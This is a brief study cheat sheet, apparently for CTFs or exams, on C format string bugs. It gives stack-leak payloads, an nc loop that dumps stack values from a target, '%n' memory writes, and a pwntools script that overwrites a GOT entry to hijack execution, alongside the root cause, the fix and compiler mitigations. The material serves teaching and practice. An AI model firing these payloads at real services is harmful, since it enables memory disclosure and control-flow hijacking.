# Format string bugs

**Signs**: your input is printed back via `printf(buf)`; sending `%p %p %p` prints hex values.

## Leak
```
%p.%p.%p.%p.%p.%p.%p.%p          stack values (find your own input: AAAAAAAA.%6$p → 0x4141414141414141)
%7$s                             read a string at the address in the 7th argument
%11$p                            canary is often a value ending in 00 near the top
```
Flag on the stack? `for i in $(seq 1 60); do echo "%$i\$p" | nc host port; done` and decode
little-endian hex chunks: `bytes.fromhex(x[2:])[::-1]`.

## Write
`%n` writes the number of chars printed so far to an address you place on the stack →
overwrite GOT entries / return addresses. pwntools: `fmtstr_payload(offset, {addr: value})`.

```python
from pwn import *
io = remote('host', 1337)
io.sendline(fmtstr_payload(6, {e.got['exit']: e.sym['win']}))
```

## Why it happens
User input is passed **as the format string**: `printf(buf)` instead of `printf("%s", buf)`. Then
`%p`/`%x` read values from the stack (leaks: canary, addresses, flag), `%s` reads memory at an
address, and `%n` **writes** to memory.
```c
fgets(buf, sizeof buf, stdin);
printf(buf);              // vulnerable
printf("%s", buf);        // fixed
```

## Fix
- Always use a constant format string; compile with `-Wformat -Wformat-security -Werror`;
  `FORTIFY_SOURCE` blocks `%n` in writable format strings.

**Explain it (exam)**: "Use of externally-controlled format string (CWE-134): `printf(buf)` lets `%p`
leak stack values (the flag / canary) and `%n` write memory. Fix: `printf("%s", buf)`."
